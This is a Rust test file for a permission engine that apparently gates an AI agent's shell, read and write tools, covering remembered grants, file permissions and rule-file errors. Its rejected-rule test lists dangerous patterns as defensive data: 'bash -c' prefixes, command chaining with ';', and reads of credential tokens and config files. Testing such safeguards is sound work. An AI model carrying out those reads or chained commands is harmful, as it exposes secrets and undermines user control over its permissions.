fn every_offered_option_is_an_allow_for_the_asking_tool() {
    let fixture = Fixture::new();
    let engine = fixture.engine();
    for access in [
        exec("cargo test --workspace"),
        write(fixture.root.join("src/main.rs")),
        read(fixture.base.join("outside/notes.txt")),
    ] {
        for option in options(check(&engine, "custom-tool", &access)) {
            assert_eq!(option.rule.effect, Effect::Allow);
            assert_eq!(option.rule.tool, ToolMatch::Named("custom-tool".to_owned()));
            assert_ne!(option.rule.target, TargetMatch::Any);
        }
    }
}

// ---------------------------------------------------------------------------
// Remembering.
// ---------------------------------------------------------------------------

#[test]
fn session_choices_last_only_as_long_as_the_engine() {
    let fixture = Fixture::new();
    let mut engine = fixture.engine();
    let option = options(verdict(&engine, &exec("cargo build"))).remove(0);
    assert_eq!(option.scope, Scope::Session);
    engine.remember(&option).unwrap();
    assert_allowed(verdict(&engine, &exec("cargo build")), Source::Session);
    assert!(!fixture.grants_file().exists());
    assert!(asks(verdict(&fixture.engine(), &exec("cargo build"))));
}

#[test]
fn project_choices_persist_across_a_reload() {
    let fixture = Fixture::new();
    let mut engine = fixture.engine();
    let offered = options(verdict(&engine, &exec("cargo test --workspace")));
    let prefix = offered
        .iter()
        .find(|option| option.id == "command-prefix-project")
        .unwrap();
    engine.remember(prefix).unwrap();
    // Twice is the same as once.
    engine.remember(prefix).unwrap();
    assert_allowed(
        verdict(&engine, &exec("cargo test -p x")),
        Source::ProjectGrant,
    );

    let reloaded = fixture.engine();
    assert_allowed(
        verdict(&reloaded, &exec("cargo test --doc")),
        Source::ProjectGrant,
    );
    let text = fs::read_to_string(fixture.grants_file()).unwrap();
    assert_eq!(text.matches("[[rule]]").count(), 1, "{text}");
}

#[test]
fn remembering_keeps_what_the_grants_file_already_holds() {
    let fixture = Fixture::new();
    let existing =
        "# My grants.\n[[rule]]\neffect = \"allow\"\ntool = \"shell\"\ncommand = \"ls\"\n";
    write_file(&fixture.grants_file(), existing);
    let mut engine = fixture.engine();
    engine
        .remember(&project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::Command("pwd".to_owned()),
        )))
        .unwrap();
    let text = fs::read_to_string(fixture.grants_file()).unwrap();
    assert!(text.starts_with(existing), "{text}");
    let reloaded = fixture.engine();
    assert!(matches!(
        verdict(&reloaded, &exec("ls")),
        Verdict::Allow { .. }
    ));
    assert!(matches!(
        verdict(&reloaded, &exec("pwd")),
        Verdict::Allow { .. }
    ));
}

#[test]
fn two_engines_appending_at_once_lose_nothing() {
    let fixture = Fixture::new();
    let config = fixture.config();
    let threads: Vec<_> = (0..4)
        .map(|thread| {
            let config = config.clone();
            std::thread::spawn(move || {
                let (mut engine, _) = Engine::load(config).unwrap();
                for index in 0..10 {
                    let command = format!("echo {thread}-{index}");
                    engine
                        .remember(&project(rule(
                            Effect::Allow,
                            "shell",
                            TargetMatch::Command(command),
                        )))
                        .unwrap();
                }
            })
        })
        .collect();
    for thread in threads {
        thread.join().unwrap();
    }
    let engine = fixture.engine();
    for thread in 0..4 {
        for index in 0..10 {
            let command = format!("echo {thread}-{index}");
            assert_allowed(verdict(&engine, &exec(&command)), Source::ProjectGrant);
        }
    }
    assert!(!PathBuf::from(format!("{}.lock", fixture.grants_file().display())).exists());
}

#[cfg(unix)]
#[test]
fn the_grants_file_is_readable_by_the_user_only() {
    use std::os::unix::fs::PermissionsExt;
    let fixture = Fixture::new();
    let mut engine = fixture.engine();
    engine
        .remember(&project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::Command("ls".to_owned()),
        )))
        .unwrap();
    let file_mode = fs::metadata(fixture.grants_file())
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(file_mode & 0o777, 0o600);
    let dir_mode = fs::metadata(fixture.grants_file().parent().unwrap())
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(dir_mode & 0o777, 0o700);
}

#[test]
fn a_corrupt_grants_file_is_not_overwritten() {
    let fixture = Fixture::new();
    let mut engine = fixture.engine();
    write_file(&fixture.grants_file(), "this is not toml");
    let err = engine
        .remember(&project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::Command("ls".to_owned()),
        )))
        .unwrap_err();
    assert!(matches!(err, PermissionError::InvalidFile { .. }), "{err}");
    assert_eq!(
        fs::read_to_string(fixture.grants_file()).unwrap(),
        "this is not toml"
    );
}

#[test]
fn over_broad_rules_are_rejected() {
    let fixture = Fixture::new();
    let outside = fixture.base.join("outside");
    let path = |text: String| TargetMatch::Path(text);
    let rejected = [
        session(Rule {
            effect: Effect::Allow,
            tool: ToolMatch::Named("shell".to_owned()),
            target: TargetMatch::Any,
        }),
        session(Rule {
            effect: Effect::Allow,
            tool: ToolMatch::Any,
            target: TargetMatch::Command("ls".to_owned()),
        }),
        session(rule(
            Effect::Deny,
            "shell",
            TargetMatch::Command("ls".to_owned()),
        )),
        session(rule(
            Effect::Ask,
            "shell",
            TargetMatch::Command("ls".to_owned()),
        )),
        session(rule(
            Effect::Allow,
            "shell",
            TargetMatch::Command("  ".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("git".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("git -c".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("bash -c".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("$X y".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("a b;".to_owned()),
        )),
        session(rule(Effect::Allow, "write", path("/**".to_owned()))),
        session(rule(Effect::Allow, "write", path("/*".to_owned()))),
        session(rule(Effect::Allow, "write", path("src/**".to_owned()))),
        session(rule(Effect::Allow, "write", path("../**".to_owned()))),
        session(rule(Effect::Allow, "write", path("*/*".to_owned()))),
        session(rule(Effect::Allow, "write", path("**/*.rs".to_owned()))),
        session(rule(
            Effect::Allow,
            "write",
            path(format!("{}/**", outside.display())),
        )),
        session(rule(Effect::Allow, "read", path("~/*".to_owned()))),
        project(rule(
            Effect::Allow,
            "read",
            path(format!("{}/*", outside.display())),
        )),
        project(rule(
            Effect::Allow,
            "write",
            path(format!("{}/notes.txt", outside.display())),
        )),
        session(rule(
            Effect::Allow,
            "read",
            path(format!("{}/token.json", fixture.credentials().display())),
        )),
        session(rule(
            Effect::Allow,
            "read",
            path(format!("{}/*", fixture.credentials().display())),
        )),
        session(rule(
            Effect::Allow,
            "read",
            path(format!("{}/*", fixture.config_dir.display())),
        )),
        session(rule(
            Effect::Allow,
            "write",
            path(fixture.user_rules_file().display().to_string()),
        )),
    ];
    for option in rejected {
        let mut engine = fixture.engine();
        let err = engine.remember(&option).unwrap_err();
        assert!(
            matches!(err, PermissionError::Rejected(_)),
            "{option:?}: {err}"
        );
        assert!(asks(verdict(&engine, &exec("ls"))));
    }
    assert!(!fixture.grants_file().exists());

    // A project option without a grants file is rejected too.
    let mut engine = fixture.engine_with(|config| config.grants_file = None);
    let err = engine
        .remember(&project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::Command("ls".to_owned()),
        )))
        .unwrap_err();
    assert!(matches!(err, PermissionError::Rejected(_)), "{err}");
}

#[test]
fn equally_narrow_rules_are_accepted() {
    let fixture = Fixture::new();
    let mut engine = fixture.engine();
    for option in [
        project(rule(
            Effect::Allow,
            "shell",
            TargetMatch::CommandPrefix("npm run test".to_owned()),
        )),
        project(rule(
            Effect::Allow,
            "write",
            TargetMatch::Path("src/lib.rs".to_owned()),
        )),
        session(rule(
            Effect::Allow,
            "read",
            TargetMatch::Path(format!("{}/*", fixture.base.join("outside").display())),
        )),
    ] {
        engine.remember(&option).unwrap();
    }
    assert!(matches!(
        verdict(&engine, &exec("npm run test -- -w")),
        Verdict::Allow { .. }
    ));
    assert!(matches!(
        verdict(&engine, &write(fixture.root.join("src/lib.rs"))),
        Verdict::Allow { .. }
    ));
}

// ---------------------------------------------------------------------------
// Rule files.
// ---------------------------------------------------------------------------

/// Loads with `text` as the user's rules file and returns the error.
fn load_error(fixture: &Fixture, text: &str) -> String {
    fixture.write_user_rules(text);
    let err = Engine::load(fixture.config()).unwrap_err();
    assert!(matches!(err, PermissionError::InvalidFile { .. }), "{err}");
    let message = err.to_string();
    assert!(
        message.contains(&fixture.user_rules_file().display().to_string()),
        "{message}"
    );
    message
}

#[test]
fn malformed_rule_files_are_errors_that_say_what_is_wrong() {
    let fixture = Fixture::new();
    let cases = [
        ("[[rule]\neffect = \"deny\"\n", "line 1"),
        (
            "[[rule]]\neffect = \"deny\"\npth = \"x\"\n",
            "unknown field `pth`",
        ),
        ("[[rules]]\neffect = \"deny\"\n", "unknown field `rules`"),
        ("[[rule]]\neffect = \"dney\"\n", "unknown variant `dney`"),
        ("[[rule]]\neffect = \"Deny\"\n", "unknown variant `Deny`"),
        ("[[rule]]\ntool = \"shell\"\n", "missing field `effect`"),
        ("[[rule]]\neffect = \"deny\"\ncommand = 3\n", "invalid type"),
        (
            "[[rule]]\neffect = \"deny\"\ncommand = \"a\"\npath = \"b\"\n",
            "rule 1: a rule may have at most one of",
        ),
        (
            "[[rule]]\neffect = \"ask\"\n\n[[rule]]\neffect = \"deny\"\ncommand_prefix = \"a\"\npath = \"b\"\n",
            "rule 2: a rule may have at most one of",
        ),
        (
            "[[rule]]\neffect = \"deny\"\ncommand = \"  \"\n",
            "`command` is empty",
        ),
        (
            "[[rule]]\neffect = \"deny\"\ncommand_prefix = \"\"\n",
            "`command_prefix` is empty",
        ),
        (
            "[[rule]]\neffect = \"deny\"\ncommand_prefix = \"git push; true\"\n",
            "could never match",
        ),
        (
            "[[rule]]\neffect = \"deny\"\ntool = \"\"\n",
            "`tool` is empty",
        ),
        (
            "[[rule]]\neffect = \"deny\"\npath = \"src/[ab].rs\"\n",
            "only `*`, `**` and `?`",
        ),
        (
            "[[rule]]\neffect = \"deny\"\npath = \"a/**b\"\n",
            "whole path component",
        ),
        ("[[rule]]\neffect = \"deny\"\npath = \"\"\n", "empty"),
        (
            "[[rule]]\neffect = \"deny\"\npath = \"~bob/x\"\n",
            "only `~/`",
        ),
    ];
    for (text, expected) in cases {
        let message = load_error(&fixture, text);
        assert!(message.contains(expected), "{text:?}: {message}");
    }
}

#[test]
fn errors_in_the_project_file_name_the_project_file() {
    let fixture = Fixture::new();
    fixture.write_project_rules("[[rule]]\neffect = \"deny\"\ncomand = \"x\"\n");
    let message = Engine::load(fixture.config()).unwrap_err().to_string();
    assert!(
        message.contains(&fixture.project_rules_file().display().to_string()),
        "{message}"
    );
    assert!(message.contains("comand"), "{message}");
}

#[test]
fn the_grants_file_may_only_allow() {
    let fixture = Fixture::new();
    write_file(
        &fixture.grants_file(),
        "[[rule]]\neffect = \"deny\"\ncommand = \"ls\"\n",
    );
    let message = Engine::load(fixture.config()).unwrap_err().to_string();
    assert!(message.contains("only contain allow rules"), "{message}");
}

#[test]
fn missing_files_have_no_rules() {
    let fixture = Fixture::new();
    let (engine, warnings) = Engine::load(EngineConfig {
        user_rules_file: Some(fixture.base.join("nowhere/rules.toml")),
        project_rules_file: Some(fixture.root.join("nowhere/rules.toml")),
        grants_file: Some(fixture.base.join("nowhere/grants.toml")),
        ..fixture.config()
    })
    .unwrap();
    assert_eq!(warnings, []);
    assert!(asks(verdict(&engine, &exec("ls"))));
    let (engine, _) = Engine::load(EngineConfig {
        project_root: fixture.root.clone(),
        ..EngineConfig::default()
    })
    .unwrap();
    assert_allowed(
        verdict(&engine, &read(fixture.root.join("src/main.rs"))),
        Source::Default,
    );
    // An empty file is fine too.
    fixture.write_user_rules("");
    fixture.engine();
}

#[test]
fn relative_settings_are_rejected() {
    let fixture = Fixture::new();
    for change in [
        (|config: &mut EngineConfig| config.project_root = PathBuf::from("project"))
            as fn(&mut EngineConfig),
        |config| config.protected_paths = vec![PathBuf::from("config")],
        |config| config.grants_file = Some(PathBuf::from("grants.toml")),
    ] {
        let mut config = fixture.config();
        change(&mut config);
        let err = Engine::load(config).unwrap_err();
        assert!(matches!(err, PermissionError::InvalidConfig(_)), "{err}");
    }
}
